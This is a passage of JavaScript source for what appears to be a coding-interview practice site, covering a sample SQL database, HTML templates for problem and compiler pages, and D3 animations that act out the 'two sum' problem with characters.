CREATE TABLE products (id INTEGER PRIMARY KEY, name TEXT NOT NULL, category TEXT, price INTEGER);
INSERT INTO products VALUES
 (1, 'Laptop', 'Electronics', 65000), (2, 'Phone', 'Electronics', 22000), (3, 'Headphones', 'Electronics', 3500),
 (4, 'Office chair', 'Furniture', 12000), (5, 'Desk', 'Furniture', 18000), (6, 'Notebook pack', 'Stationery', 450),
 (7, 'Pen set', 'Stationery', 300), (8, 'Water bottle', 'Home', 800), (9, 'Monitor', 'Electronics', 14000);

CREATE TABLE orders (id INTEGER PRIMARY KEY, customer_id INTEGER REFERENCES customers(id), order_date TEXT, status TEXT);
INSERT INTO orders VALUES
 (1, 1, '2024-01-03', 'delivered'), (2, 2, '2024-01-04', 'delivered'), (3, 1, '2024-01-10', 'delivered'),
 (4, 3, '2024-01-15', 'cancelled'), (5, 4, '2024-02-01', 'delivered'), (6, 2, '2024-02-03', 'shipped'),
 (7, 5, '2024-02-14', 'delivered'), (8, 1, '2024-02-20', 'shipped'), (9, 6, '2024-03-02', 'pending'),
 (10, 4, '2024-03-05', 'delivered'), (11, NULL, '2024-03-06', 'pending'), (12, 3, '2024-03-08', 'delivered');

CREATE TABLE order_items (order_id INTEGER REFERENCES orders(id), product_id INTEGER REFERENCES products(id), quantity INTEGER);
INSERT INTO order_items VALUES
 (1, 1, 2), (1, 3, 2), (2, 6, 20), (2, 7, 10), (3, 4, 4), (3, 5, 2), (4, 2, 1), (5, 9, 3), (5, 3, 3),
 (6, 8, 25), (7, 1, 1), (7, 2, 2), (8, 6, 50), (9, 5, 1), (10, 4, 6), (11, 7, 5), (12, 2, 3), (12, 8, 6);
`;
// [table, columns, what it holds]
const PR_DB_TABLES=[
 ['departments','id, name, city','6 departments'],
 ['employees','id, name, email, dept_id, manager_id, salary, hire_date, city','16 employees, salaries in rupees a year'],
 ['customers','id, name, city, signup_date','8 business customers'],
 ['products','id, name, category, price','9 products, prices in rupees'],
 ['orders','id, customer_id, order_date, status','12 orders'],
 ['order_items','order_id, product_id, quantity','what each order contains']];
// Coding practice pages: the HTML for the hub and each problem. Used by the app (coding.js) and by gh_build.js,
// so the pre-rendered page and the app show the same text. x = { H, esc }.
const CODESVG='<svg viewBox="0 0 24 24" aria-hidden="true"><path d="M8.5 7 3.5 12l5 5M15.5 7l5 5-5 5" fill="none" stroke="currentColor" stroke-width="2.2" stroke-linecap="round" stroke-linejoin="round"/></svg>';
const PR_EXT={js:'solution.js',ts:'solution.ts',py:'solution.py',sql:'query.sql'};
const prRoute=p=>'practice-'+(p.lang==='js'?'js-':'')+p.id;
const prFind=id=>PROBS.find(p=>prRoute(p)===id);
const prIsRoute=id=>id==='practice'||id==='practice-problems'||!!prFind(id);
// Search titles: the long form when it fits in 60 characters, otherwise a shorter one.
const prTitle=p=>{const L=PR_LANG[p.lang],a=`${p.t} in ${L}: Coding Interview Practice`,b=`${p.t} in ${L}: Practice Problem`,c=`${p.t} in ${L}`;return a.length<=60?a:b.length<=60?b:c.length<=60?c:p.t;};
const PR_HUB_TITLE='Coding Interview Problems: JavaScript, Python, SQL';
const prHubDesc=()=>`${PROBS.length} coding interview problems in JavaScript, TypeScript, Python and SQL. Write code in your browser, run the tests and get hints. Free, no sign-up.`;
const PR_IDE_TITLE='Online Compiler: JavaScript, TypeScript, Python, SQL';
const PR_IDE_DESC='Free online compiler for JavaScript, TypeScript, Python and SQL. Run code in your browser, with a sample database for SQL practice. No sign-up.';
const PR_IDE_LANGS=[['js','JavaScript'],['ts','TypeScript'],['py','Python'],['sql','SQL']];
// The blank compiler that the Practice link opens.
function compilerHTML(x){
  return `<header class="lhead"><nav class="crumbs" aria-label="Breadcrumb"><a href="${x.H('home')}">Home</a><span>/</span><span>Online compiler</span></nav><h1>Online compiler</h1>
  <p class="lead">Write and run JavaScript, TypeScript, Python or SQL in your browser. Your code stays on your device.</p></header>
  <div class="sec ide" id="ide"><div class="ide-bar"><div class="pl-tabs ide-l" role="group" aria-label="Language">${PR_IDE_LANGS.map(([k,n],i)=>`<button data-lang="${k}" aria-pressed="${i===0}">${n}</button>`).join('')}</div></div>
  <div class="ide-main"><div class="pg cxg"><div class="pg-ed"><div class="pg-tabs"><span class="pg-name">main.js</span></div><pre class="cx-start"><code>// The editor loads with JavaScript.</code></pre></div></div></div>
  <div class="ide-db" hidden><h2 class="lh">Sample database</h2><p class="cx-sub">Every run starts from a fresh copy, so you can insert, update or delete freely. Click a table to see its rows.</p><ul class="ide-tables">${PR_DB_TABLES.map(([t,c,d])=>`<li><button class="ide-t" data-table="${t}"><b>${t}</b><span>${x.esc(c)}</span><i>${x.esc(d)}</i></button></li>`).join('')}</ul><details class="cx-db"><summary>The SQL that creates it</summary><pre><code>${x.esc(PR_SAMPLE_DB)}</code></pre></details></div>
  <noscript><p>The compiler needs JavaScript to run code.</p></noscript></div>`;
}
const prLes=(M,id)=>{for(const m of M){const s=m.secs.find(y=>y.id===id);if(s)return s;}return null;};
// Problems that practise a lesson, for the "Practise this" box on lesson pages.
const prFor=lid=>PROBS.filter(p=>p.les.includes(lid));
function prRelHTML(x,lid){
  const ps=prFor(lid);if(!ps.length)return'';
  return `<div class="cx-rel"><h2 class="lh">Practise this</h2><ul>${ps.map(p=>`<li><a href="${x.H(prRoute(p))}">${x.esc(p.t)}</a><span>${PR_LANG[p.lang]} · ${PR_LV[p.lv]}</span></li>`).join('')}</ul></div>`;
}
function prMeta(p){return `<p class="cx-meta"><span class="cx-lang cx-${p.lang}">${PR_LANG[p.lang]}</span><span class="cx-lv cx-lv-${p.lv}">${PR_LV[p.lv]}</span></p>`;}
function codeHubHTML(x,done){
  done=done||{};
  const n=PROBS.length,cnt=k=>PROBS.filter(p=>p.lang===k).length;
  return `<header class="lhead"><nav class="crumbs" aria-label="Breadcrumb"><a href="${x.H('home')}">Home</a><span>/</span><span>Coding problems</span></nav><h1>Coding problems</h1>
  <p class="lead">${n} interview problems to solve in your browser. Write your code, run it, and check it against tests. Hints are there when you're stuck.</p></header>
  <div class="sec cx-hub"><div class="pl-tabs cx-f" role="group" aria-label="Language"><button data-lang="" aria-pressed="true">All <i>${n}</i></button>${Object.keys(PR_LANG).map(k=>`<button data-lang="${k}" aria-pressed="false">${PR_LANG[k]} <i>${cnt(k)}</i></button>`).join('')}</div>
  <p class="lbl cx-count" role="status"></p>
  ${PR_GROUPS.map(([g,h,sub])=>{const ps=PROBS.filter(p=>p.g===g);return ps.length?`<section class="cx-g" data-g="${g}"><h2>${x.esc(h)}</h2><p class="cx-sub">${x.esc(sub)}</p><ol class="cx-list">${ps.map(p=>`<li data-lang="${p.lang}"><a href="${x.H(prRoute(p))}"><b>${x.esc(p.t)}</b><span class="cx-lang cx-${p.lang}">${PR_LANG[p.lang]}</span><span class="cx-lv cx-lv-${p.lv}">${PR_LV[p.lv]}</span>${done[p.id]?'<span class="cx-ok">Solved</span>':''}</a></li>`).join('')}</ol></section>`:'';}).join('')}
  <div class="cx-how prose"><h2>How it works</h2><ul><li>Your code runs in your own browser. Nothing is sent to a server, and there's no account to make.</li><li><b>Run</b> checks your code against the examples and shows what it prints. <b>Submit</b> runs every test, including hidden ones.</li><li>TypeScript is checked by the real TypeScript compiler, Python runs on Pyodide and SQL runs on SQLite. Each one downloads once, the first time you use it.</li><li>Your code and your solved problems are saved in this browser.</li></ul><p>To write anything you like, open the <a href="${x.H('practice')}">online compiler</a>.</p></div></div>`;
}
function codePageHTML(x,p,M){
  const i=PROBS.indexOf(p),prev=PROBS[i-1],next=PROBS[i+1],grp=PR_GROUPS.find(g=>g[0]===p.g);
  const les=(p.les||[]).map(id=>prLes(M,id)).filter(Boolean);
  const ex=(p.tests||[]).filter(t=>t.ex).concat((p.types||[]).filter(t=>t.ex));
  return `<header class="lhead"><nav class="crumbs" aria-label="Breadcrumb"><a href="${x.H('home')}">Home</a><span>/</span><a href="${x.H('practice-problems')}">Coding problems</a><span>/</span><span>${x.esc(grp[1])}</span></nav><h1>${x.esc(p.t)}</h1>${prMeta(p)}</header>
  <div class="cx" data-pr="${p.id}"><div class="cx-q"><div class="prose">${p.q}</div>
  ${pvHTML(x,p)}
  ${p.lang==='sql'?`<details class="cx-db"><summary>Tables and sample data</summary><pre><code>${x.esc(p.db)}</code></pre></details>`:''}
  ${ex.length?`<h2 class="lh">Example tests</h2><ul class="cx-ex">${ex.map(t=>`<li>${x.esc(t.n)}</li>`).join('')}</ul>`:''}</div>
  <div class="cx-help"><h2 class="lh">Hints</h2><div class="cx-hints">${p.hints.map((h,k)=>`<details class="cx-hint"><summary>Hint ${k+1}</summary><p>${x.esc(h)}</p></details>`).join('')}</div>
  <h2 class="lh">Solution</h2><details class="cx-sol"><summary>Show the solution</summary><p class="cx-lock" hidden>Submit your code once to open the solution. You learn more from a try that fails than from reading the answer first.</p><div class="cx-solb"><pre><code>${x.esc(p.sol)}</code></pre><div class="prose">${p.why}</div></div></details>
  ${les.length?`<p class="cx-les">Revise the idea: ${les.map(s=>`<a href="${x.H(s.id)}">${x.esc(s.h)}</a>`).join(', ')}</p>`:''}</div>
  <div class="cx-ed" id="cx-ed"><div class="pg cxg"><div class="pg-ed"><div class="pg-tabs"><span class="pg-name">${PR_EXT[p.lang]}</span></div><pre class="cx-start"><code>${x.esc(p.start)}</code></pre></div><p class="viz-s">The code editor and tests load with JavaScript.</p></div></div></div>
  <nav class="pnav" aria-label="Problem navigation">${prev?`<a href="${x.H(prRoute(prev))}"><span>Previous problem</span><b>${x.esc(prev.t)}</b></a>`:`<a href="${x.H('practice-problems')}"><span>Back to</span><b>All coding problems</b></a>`}${next?`<a href="${x.H(prRoute(next))}"><span>Next problem</span><b>${x.esc(next.t)}</b></a>`:`<a href="${x.H('practice-problems')}"><span>Back to</span><b>All coding problems</b></a>`}</nav>`;
}
// The shell for each coding problem's animation. The films themselves are in pfilm.js
// (two sum) and pscenes.js (the rest, built with the character kit in pkit.js).
// The panel is always dark (.viz), so the colours below are fixed rather than theme variables.
const PVC={cell:'#1c2742',line:'#475577',ink:'#e8ecf5',mute:'#aab6cf',acc:'#8f8cff',yel:'#fcd34d',ok:'#51cf66',bad:'#ff8787',teal:'#3bc9db',okbg:'#173a2a',badbg:'#3a1d24',accbg:'#25265a'};

// The server-rendered shell. The browser replaces it with the film and its controls.
function pvHTML(x,p){const fm=typeof PFILM==='object'&&PFILM[p.id];if(!fm)return'';
  return `<div class="viz pv" data-viz="pv-${p.id}"><p class="viz-t">${x.esc(fm.title)}</p><p class="viz-s">${x.esc(fm.sub)}</p>${pfSteps(x.esc,p.id)}</div>`;}
// Playing animations for the coding problems: things move continuously, like a short film.
// Each film is a list of timed phases. A phase changes the scene state S as its progress p
// goes from 0 to 1. To draw any moment t, the scene starts from its first state and replays
// every phase up to t, so the film can be paused, scrubbed and replayed exactly.
// This file holds no DOM or D3 code at the top level, so the build can read the captions.
const pfEase=p=>p<.5?4*p*p*p:1-Math.pow(-2*p+2,3)/2;
const pfLerp=(a,b,p)=>a+(b-a)*p;
const pfSeg=(p,a,b)=>Math.max(0,Math.min(1,(p-a)/(b-a)));

const PFILM={
'two-sum':{
  title:'Watch Scout and Keeper solve two sum',
  sub:'nums = [5, 2, 8, 4, 7] and target = 11. Scout walks the array. Keeper guards the Map of numbers already seen.',
  w:640,h:330,
  N:[5,2,8,4,7],T:11,
  cx:k=>30+k*66,KX:375,KPX:432,dy:k=>122+k*40,
  init(){const f=this;return{
    cells:f.N.map(()=>({op:0,dy:-24,hl:0,ok:0})),tgt:0,
    sc:{x:-40,hop:0,w:0,carry:'',cx:0,cy:0,cfree:0,bub:'',bop:0,jump:0},
    kp:{shake:0,nod:0,jump:0,say:'',sop:0,op:0},
    dr:f.N.slice(0,4).map(()=>({op:0,glow:0,out:0})),cab:0,
    glass:{op:0,y:f.dy(0)},arc:0,ans:0,conf:0};},
  phases(){
    const f=this,N=f.N,T=f.T,P=[],home=k=>f.cx(k)+28;
    const walk=(S,a,b,p)=>{const q=pfEase(p);S.sc.x=pfLerp(a,b,q);S.sc.w=Math.abs(b-a)*q/11;};
    P.push({d:1600,c:'Meet Scout, who walks the array, and Keeper, who guards the Map.',f:(S,p)=>{
      S.cells.forEach((c,k)=>{const q=pfEase(pfSeg(p,k*.1,k*.1+.4));c.op=q;c.dy=pfLerp(-24,0,q);});S.tgt=pfSeg(p,.5,.8);
      S.cab=pfSeg(p,.3,.7);S.kp.op=pfSeg(p,.4,.8);walk(S,-40,home(0)-90,pfSeg(p,.2,1));}});
    let from=home(0)-90;
    N.forEach((v,i)=>{
      const need=T-v,last=i===N.length-1,rows=i,a=from,b=home(i);
      P.push({d:400+Math.abs(b-a)*3.2,c:`Scout walks to nums[${i}], which is ${v}.`,f:(S,p)=>{walk(S,a,b,p);S.kp.sop=1-pfSeg(p,0,.3);
        S.cells.forEach((c,k)=>{c.hl=k===i?pfSeg(p,.6,1):0;});}});
      P.push({d:1300,c:`Scout picks up ${v}. Its partner must be 11 − ${v} = ${need}.`,f:(S,p)=>{S.sc.x=b;
        S.sc.hop=Math.sin(Math.PI*pfSeg(p,0,.5))*22;const q=pfEase(pfSeg(p,0,.5));
        S.sc.carry=String(v);S.sc.cfree=1-q;S.sc.cx=pfLerp(f.cx(i)+28,b,q);S.sc.cy=pfLerp(64,300-118,q);
        S.sc.bub=`11 − ${v} = ${need}. I need a ${need}!`;S.sc.bop=pfSeg(p,.45,.7);S.cells[i].hl=1;}});
      P.push({d:400+Math.abs(f.KX-b)*3.2,c:'Scout carries it to Keeper and asks for the partner.',f:(S,p)=>{walk(S,b,f.KX,p);S.sc.bop=1;S.cells[i].hl=1-pfSeg(p,0,.4);}});
      const chk=rows?Math.max(900,rows*420):800;
      P.push({d:chk,c:rows?`Keeper looks through the Map for a ${need}.`:'Keeper’s Map is still empty.',f:(S,p)=>{S.sc.x=f.KX;S.sc.bop=1-pfSeg(p,0,.2);
        if(rows){S.glass.op=p<.08?p/.08:last?1:1-pfSeg(p,.85,1);const q=last?pfEase(pfSeg(p,0,.75)):pfEase(pfSeg(p,0,.8));S.glass.y=pfLerp(f.dy(0),f.dy(rows-1),q);}
        if(last){const g=pfSeg(p,.75,1);S.dr[3].glow=g;S.dr[3].out=g;S.kp.say='Yes! 4 is at index 3.';S.kp.sop=g;}
        else{S.kp.shake=pfSeg(p,.65,1);S.kp.say=rows?`No ${need} in here.`:'Nothing in here yet.';S.kp.sop=pfSeg(p,.6,.8);}}});
      if(!last){
        P.push({d:1200,c:`Keeper files ${v} → ${i} in the Map, so a later number can find it.`,f:(S,p)=>{S.sc.x=f.KX;S.glass.op=0;S.kp.shake=0;
          const q=pfEase(pfSeg(p,0,.75));S.sc.cfree=q;S.sc.cx=pfLerp(f.KX,f.cx(0)>0?540:540,q);S.sc.cy=pfLerp(300-118,f.dy(i)+16,q)-Math.sin(Math.PI*q)*40;
          if(p>.75){S.sc.carry='';}S.dr[i].op=pfSeg(p,.7,.9);S.kp.nod=pfSeg(p,.6,1);S.kp.say='Got it, saved.';S.kp.sop=pfSeg(p,.3,.5);}});
        from=f.KX;
      }else{
        P.push({d:2000,c:'They found the pair: 4 at index 3 and 7 at index 4 add up to 11.',f:(S,p)=>{S.sc.x=f.KX;S.glass.op=1-pfSeg(p,0,.2);S.dr[3].glow=1;S.dr[3].out=1;S.kp.sop=1-pfSeg(p,.1,.25);
          S.sc.jump=Math.abs(Math.sin(Math.PI*2*p))*(1-p*.3);S.kp.jump=Math.abs(Math.sin(Math.PI*2*p+.6))*(1-p*.3);S.conf=p;S.arc=pfEase(pfSeg(p,.1,.6));
          S.cells[3].ok=pfSeg(p,.1,.4);S.cells[4].ok=pfSeg(p,.1,.4);}});
        P.push({d:2400,c:'Return [3, 4]. Scout walked the array once, so the time is O(n).',f:(S,p)=>{S.sc.x=f.KX;S.dr[3].glow=1;S.dr[3].out=1;S.kp.sop=0;S.arc=1;S.cells[3].ok=1;S.cells[4].ok=1;S.conf=1+p;S.ans=pfEase(pfSeg(p,0,.3));}});
      }
    });
    return P;
  },
  build(g){
    const f=this,C=PVC,GY=300;
    const el=(p,tag,a)=>{const e=p.append(tag);for(const k in a)e.attr(k,a[k]);return e;};
    const txt=(p,x,y,s,size,fill,w)=>el(p,'text',{x,y,'font-size':size||16,fill:fill||C.mute,'font-weight':w||400}).text(s);
    const mix=(a,b,p)=>p<=0?a:p>=1?b:d3.interpolateRgb(a,b)(p);
    el(g,'line',{x1:10,x2:630,y1:GY,y2:GY,stroke:C.line,'stroke-width':2});
    const tgt=txt(g,30,24,'target = 11',18,C.ink,600);
    // The array.
    const cells=f.N.map((v,k)=>{const c=el(g,'g',{});const b=el(c,'rect',{width:56,height:48,rx:9,'stroke-width':2.5});
      el(c,'text',{x:28,y:33,'text-anchor':'middle','font-size':24,'font-weight':700,fill:C.ink}).text(v);
      el(c,'text',{x:28,y:66,'text-anchor':'middle','font-size':14,fill:C.mute}).text(k);return{c,b};});
    const arc=el(g,'path',{d:`M${f.cx(3)+28} 38 Q ${f.cx(3)+61} 4 ${f.cx(4)+28} 38`,fill:'none',stroke:C.ok,'stroke-width':3});
    const AL=arc.node().getTotalLength?arc.node().getTotalLength():90;arc.attr('stroke-dasharray',AL);
    const ans=txt(g,30,146,'return [3, 4]',24,C.ok,700);
    // The Map, drawn as Keeper's cabinet of drawers.
    const cab=el(g,'g',{});el(cab,'rect',{x:470,y:96,width:156,height:GY-96,rx:10,fill:'#141c33',stroke:C.line,'stroke-width':2});
    txt(cab,548,90,'Map',15,C.mute).attr('text-anchor','middle');
    const dr=f.N.slice(0,4).map((v,k)=>{const d=el(cab,'g',{});const slot=el(cab,'rect',{x:480,y:f.dy(k),width:136,height:32,rx:6,fill:'none',stroke:C.line,'stroke-dasharray':'4 4'});
      const b=el(d,'rect',{x:480,y:f.dy(k),width:136,height:32,rx:6,'stroke-width':2});el(d,'circle',{cx:600,cy:f.dy(k)+16,r:3,fill:C.mute});
      txt(d,494,f.dy(k)+22,`${v}  →  ${k}`,17,C.ink,600);return{d,b,slot};});
    const glass=el(g,'g',{});el(glass,'circle',{cx:0,cy:0,r:13,fill:'none',stroke:C.yel,'stroke-width':3});el(glass,'line',{x1:9,y1:9,x2:20,y2:20,stroke:C.yel,'stroke-width':4,'stroke-linecap':'round'});
    // A character: feet at (0,0), drawn upward.
    const person=(col,glasses)=>{const p=el(g,'g',{}),legs=[0,1].map(()=>el(p,'line',{stroke:col,'stroke-width':5,'stroke-linecap':'round'})),
      arms=[0,1].map(()=>el(p,'line',{stroke:col,'stroke-width':5,'stroke-linecap':'round'})),body=el(p,'ellipse',{cx:0,cy:-40,rx:17,ry:21,fill:col}),
      head=el(p,'g',{});el(head,'circle',{cx:0,cy:-74,r:15,fill:col});[-5,5].forEach(x=>el(head,'circle',{cx:x,cy:-76,r:2.6,fill:'#0b1020'}));
      el(head,'path',{d:'M-6 -68 Q 0 -63 6 -68',fill:'none',stroke:'#0b1020','stroke-width':2,'stroke-linecap':'round'});
      if(glasses)[-5,5].forEach(x=>el(head,'circle',{cx:x,cy:-76,r:5,fill:'none',stroke:'#0b1020','stroke-width':1.5}));
      return{p,legs,arms,head};};
    const sc=person(C.teal),kp=person(C.acc,1);
    const card=el(g,'g',{});el(card,'rect',{x:-22,y:-17,width:44,height:34,rx:7,fill:C.yel});const cardT=el(card,'text',{y:8,'text-anchor':'middle','font-size':22,'font-weight':700,fill:'#14183a'});
    const bubble=(w)=>{const b=el(g,'g',{});const r=el(b,'rect',{x:-w/2,y:-18,width:w,height:36,rx:12,fill:C.ink});el(b,'path',{d:'M-8 17 L0 30 L8 17 Z',fill:C.ink});
      const t=el(b,'text',{y:6,'text-anchor':'middle','font-size':15,'font-weight':600,fill:'#14183a'});return{b,r,t};};
    const sb=bubble(250),kb=bubble(210);
    const conf=d3.range(28).map(k=>el(g,'rect',{width:7,height:11,rx:2,fill:[C.yel,C.ok,C.teal,C.acc,C.bad][k%5]}));
    const pose=(P,x,y,w,armsUp,extra)=>{const sw=Math.sin(w)*.45,bob=-Math.abs(Math.sin(w))*3;
      P.p.attr('transform',`translate(${x},${GY-y+bob})`);
      P.legs[0].attr('x1',-6).attr('y1',-22).attr('x2',-6+Math.sin(sw)*20).attr('y2',0);P.legs[1].attr('x1',6).attr('y1',-22).attr('x2',6-Math.sin(sw)*20).attr('y2',0);
      if(armsUp){P.arms[0].attr('x1',-14).attr('y1',-50).attr('x2',-13).attr('y2',-94);P.arms[1].attr('x1',14).attr('y1',-50).attr('x2',13).attr('y2',-94);}
      else{P.arms[0].attr('x1',-14).attr('y1',-50).attr('x2',-24-Math.sin(sw)*6).attr('y2',-26);P.arms[1].attr('x1',14).attr('y1',-50).attr('x2',24+Math.sin(sw)*6).attr('y2',-26);}
      P.head.attr('transform',extra||'');};
    return S=>{
      tgt.attr('opacity',S.tgt);
      S.cells.forEach((s,k)=>{cells[k].c.attr('transform',`translate(${f.cx(k)},${40+s.dy})`).attr('opacity',s.op);
        cells[k].b.attr('fill',mix(mix(C.cell,'#2b3354',s.hl),C.okbg,s.ok)).attr('stroke',mix(mix(C.line,C.yel,s.hl),C.ok,s.ok));});
      arc.attr('stroke-dashoffset',AL*(1-S.arc)).attr('opacity',S.arc?1:0);ans.attr('opacity',S.ans);
      cab.attr('opacity',S.cab);
      S.dr.forEach((s,k)=>{dr[k].d.attr('opacity',s.op).attr('transform',`translate(${-26*s.out},0)`);dr[k].b.attr('fill',mix(C.cell,C.okbg,s.glow)).attr('stroke',mix(C.line,C.ok,s.glow));});
      glass.attr('transform',`translate(${470-4},${S.glass.y+16})`).attr('opacity',S.glass.op);
      const sJ=S.sc.jump*34,kJ=S.kp.jump*34,carrying=!!S.sc.carry&&S.sc.cfree===0;
      pose(sc,S.sc.x,S.sc.hop+sJ,S.sc.w,carrying);
      const shake=Math.sin(S.kp.shake*Math.PI*6)*5*(S.kp.shake<1?1:0),nod=Math.sin(S.kp.nod*Math.PI*4)*4*(S.kp.nod<1?1:0);
      pose(kp,f.KPX,kJ,0,false,`translate(${shake},${nod})`);kp.p.attr('opacity',S.kp.op);
      // The card rides above Scout's head, or flies on its own path.
      const cx=S.sc.cfree>0?S.sc.cx:S.sc.x,cy=S.sc.cfree>0?S.sc.cy:GY-118-S.sc.hop-sJ;
      card.attr('transform',`translate(${cx},${cy})`).attr('opacity',S.sc.carry?1:0);cardT.text(S.sc.carry);
      const bx=Math.max(130,Math.min(500,S.sc.x));sb.b.attr('transform',`translate(${bx},${GY-170-S.sc.hop})`).attr('opacity',S.sc.bop);sb.t.text(S.sc.bub);
      kb.b.attr('transform',`translate(${f.KPX-80},${GY-155-kJ})`).attr('opacity',S.kp.sop);kb.t.text(S.kp.say);
      conf.forEach((r,k)=>{const t=S.conf,ok=t>0&&t<2;if(!ok){r.attr('opacity',0);return;}const x0=300+((k*97)%300)-80,sp=.5+((k*37)%10)/10;
        r.attr('opacity',t>1.6?(2-t)/.4:1).attr('transform',`translate(${x0+Math.sin(t*6+k)*14},${-20+t*170*sp}) rotate(${t*360*sp+k*40})`);});
    };
  }
}
};
// The captions in order, for the text version and the server-rendered page.
const pfCaps=id=>PFILM[id].phases().map(p=>p.c).filter((c,i,a)=>c&&c!==a[i-1]);
const pfSteps=(esc,id)=>`<details class="pv-all"><summary>Read what happens, as text</summary><ol>${pfCaps(id).map(c=>`<li>${esc(c)}</li>`).join('')}</ol></details>`;
// A small kit for acting out a problem with characters, used by pscenes.js.
// A scene has a cast (characters standing on the ground line), items (boxes, number chips,
// text, frames and lines) and a script of steps. Each step has a caption, a length in ms
// and actions that run together over that time, such as walk, say, pick, drop, move or set.
// pfScene turns a scene into a film that pfMount (coding.js) plays, pauses and scrubs.
const PFCOL={ink:'#e8ecf5',mute:'#aab6cf',yel:'#fcd34d',ok:'#51cf66',bad:'#ff8787',acc:'#8f8cff',teal:'#3bc9db',coral:'#ff9f6b',pink:'#f783ac',line:'#475577',cell:'#1c2742',okbg:'#173a2a',badbg:'#3a1d24',hlbg:'#2b3354',dark:'#14183a'};
const pfClone=o=>JSON.parse(JSON.stringify(o));

function pfScene(sp){
  const W=sp.w||640,H=sp.h||330,GY=sp.gy||300;
  const head=(S,a,k)=>{const A=S.A[a];return{x:A.x,y:GY-118-A.hop-A.jump*34-k*34};};
  const itemDefault={x:0,y:0,w:56,h:44,t:'',op:1,hl:0,ok:0,bad:0,dim:0,draw:1,x2:0,y2:0,size:0};
  const num=v=>typeof v==='number';
  // Each action reads the state as the step began (the film replays from the start), so
  // "from" values are simply the current ones.
  const ACT={
    walk:(S,p,a,x)=>{const A=S.A[a],s=A.x,q=pfEase(p);A.x=pfLerp(s,x,q);A.w=Math.abs(x-s)*q/11;},
    say:(S,p,a,t)=>{const A=S.A[a],same=A.bub===t;A.bub=t;A.said=S.si;A.bop=same?Math.max(A.bop,pfSeg(p,0,.2)):pfSeg(p,0,.2);},
    hush:(S,p,a)=>{const A=S.A[a];A.bop=A.bop*(1-pfSeg(p,0,.3));},
    hop:(S,p,a)=>{S.A[a].hop=Math.sin(Math.PI*p)*22;},
    jump:(S,p,a)=>{S.A[a].jump=Math.abs(Math.sin(Math.PI*2*p))*(1-p*.3);},
    shake:(S,p,a)=>{S.A[a].shake=p;},
    nod:(S,p,a)=>{S.A[a].nod=p;},
    show:(S,p,id)=>{const it=S.I[id],s=it.op;it.op=pfLerp(s,1,pfSeg(p,0,.4));},
    hide:(S,p,id)=>{const it=S.I[id],s=it.op;it.op=pfLerp(s,0,pfSeg(p,0,.4));},
    set:(S,p,id,o)=>{const it=S.I[id],q=pfEase(p);for(const k in o){if(num(o[k])&&num(it[k]))it[k]=pfLerp(it[k],o[k],q);else if(p>0)it[k]=o[k];}},
    move:(S,p,id,x,y,arc)=>{const it=S.I[id],q=pfEase(p),sx=it.x,sy=it.y;it.x=pfLerp(sx,x,q);it.y=pfLerp(sy,y,q)-Math.sin(Math.PI*q)*(arc||0);},
    pick:(S,p,a,id)=>{const it=S.I[id],A=S.A[a],q=pfEase(p);const k=A.hold.indexOf(id)>=0?A.hold.indexOf(id):A.hold.length,h=head(S,a,k);
      if(it.held!==a){it.x=pfLerp(it.x,h.x,q);it.y=pfLerp(it.y,h.y,q)-Math.sin(Math.PI*q)*30;}it.op=Math.max(it.op,pfSeg(p,0,.2));if(p>=1&&A.hold.indexOf(id)<0){A.hold.push(id);it.held=a;}},
    drop:(S,p,a,id,x,y)=>{const it=S.I[id],A=S.A[a],q=pfEase(p);const k=Math.max(0,A.hold.indexOf(id)),h=head(S,a,k);
      if(p>0){A.hold=A.hold.filter(z=>z!==id);it.held=null;}it.x=pfLerp(h.x,x,q);it.y=pfLerp(h.y,y,q)-Math.sin(Math.PI*q)*40;},
    give:(S,p,a,b,id)=>{const it=S.I[id],A=S.A[a],B=S.A[b],q=pfEase(p);const h=head(S,a,Math.max(0,A.hold.indexOf(id))),g=head(S,b,B.hold.length);
      if(p>0){A.hold=A.hold.filter(z=>z!==id);it.held=null;}it.x=pfLerp(h.x,g.x,q);it.y=pfLerp(h.y,g.y,q)-Math.sin(Math.PI*q)*30;if(p>=1){B.hold.push(id);it.held=b;}},
    party:(S,p)=>{S.party=p;}
  };
  const F={title:sp.title,sub:sp.sub,w:W,h:H,
    init(){const I={},A={};for(const k in sp.items)I[k]=Object.assign({},itemDefault,sp.items[k],{held:null});
      for(const k in sp.cast){const c=sp.cast[k];A[k]={x:c.x,hop:0,w:0,bub:'',bop:0,jump:0,shake:0,nod:0,hold:[]};}return{I,A,party:0};},
    phases(){let last='';return sp.steps.map((st,i)=>{const[c0,d,...acts]=st;const c=c0||last;last=c;return{c,d,f:(S,p)=>{S.si=i;
      // A speech bubble fades by itself two steps after it was said.
      for(const k in S.A){const A=S.A[k];if(A.bop>0&&A.said!=null&&A.said<i-1)A.bop*=1-pfSeg(p,0,.3);}
      // Bounces and wobbles last one step only.
      for(const k in S.A){const A=S.A[k];A.hop=0;A.jump=0;A.shake=0;A.nod=0;A.w=0;}if(S.party>=1)S.party=0;
      acts.forEach(a=>{const fn=ACT[a[0]];if(!fn)throw new Error('pfScene: unknown action '+a[0]);fn(S,p,...a.slice(1));});}};});},
    build(g){
      const C=PFCOL,col=n=>C[n]||n||C.ink;
      const el=(p,tag,a)=>{const e=p.append(tag);for(const k in a)e.attr(k,a[k]);return e;};
      const mix=(a,b,p)=>p<=0?a:p>=1?b:d3.interpolateRgb(a,b)(p);
      el(g,'line',{x1:10,x2:W-10,y1:GY,y2:GY,stroke:C.line,'stroke-width':2});
      const layers={back:el(g,'g',{}),mid:el(g,'g',{}),cast:el(g,'g',{}),top:el(g,'g',{}),talk:el(g,'g',{})};
      const R={};
      for(const id in sp.items){const it=sp.items[id],k=it.k||'box';
        if(k==='frame'){const e=el(layers.back,'g',{});R[id]={k,e,r:el(e,'rect',{rx:12,fill:'none',stroke:C.line,'stroke-width':2,'stroke-dasharray':it.dash?'5 5':null}),
          l:el(e,'text',{'font-size':14,fill:C.mute,'text-anchor':'middle'})};}
        else if(k==='line'){R[id]={k,e:el(layers.back,'path',{fill:'none','stroke-width':it.sw||3,pathLength:1,'stroke-dasharray':1,'stroke-linecap':'round'})};}
        else if(k==='text'){R[id]={k,e:el(layers.mid,'text',{'text-anchor':it.anchor||'start','font-weight':it.bold?700:400})};}
        else if(k==='chip'){const e=el(layers.top,'g',{});R[id]={k,e,r:el(e,'rect',{rx:10}),t:el(e,'text',{'text-anchor':'middle','font-weight':700})};}
        else{const e=el(layers.mid,'g',{});R[id]={k:'box',e,r:el(e,'rect',{rx:8,'stroke-width':2.5}),t:el(e,'text',{'text-anchor':'middle','font-weight':600}),s:it.sub!=null?el(e,'text',{'text-anchor':'middle','font-size':13,fill:C.mute}):null};}
      }
